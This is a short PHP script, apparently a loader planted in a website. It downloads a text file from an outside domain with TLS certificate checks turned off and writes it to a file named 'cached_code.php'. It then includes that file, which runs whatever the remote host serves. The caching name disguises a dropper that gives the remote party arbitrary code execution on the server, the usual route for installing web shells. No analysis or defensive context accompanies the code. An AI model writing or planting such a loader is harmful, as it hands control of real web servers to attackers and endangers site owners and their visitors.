<?php
function fetchAndSaveCode($url, $filename) {
    $kode = @file_get_contents($url);
    
    if ($kode === false) {
        $ch = curl_init();
        curl_setopt($ch, CURLOPT_URL, $url);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
        curl_setopt($ch, CURLOPT_FOLLOWLOCATION, true);
        curl_setopt($ch, CURLOPT_TIMEOUT, 10);
        $kode = curl_exec($ch);
        curl_close($ch);
    }

    if ($kode !== false && !empty($kode)) {
        file_put_contents($filename, $kode);
        return true;
    }

    return false;
}

$url = "https://seneporno.com/4.txt";
$filename = "cached_code.php";

if (fetchAndSaveCode($url, $filename)) {
    include($filename);
} else {
    die("Gagal mengambil dan menyimpan data.");
}
?>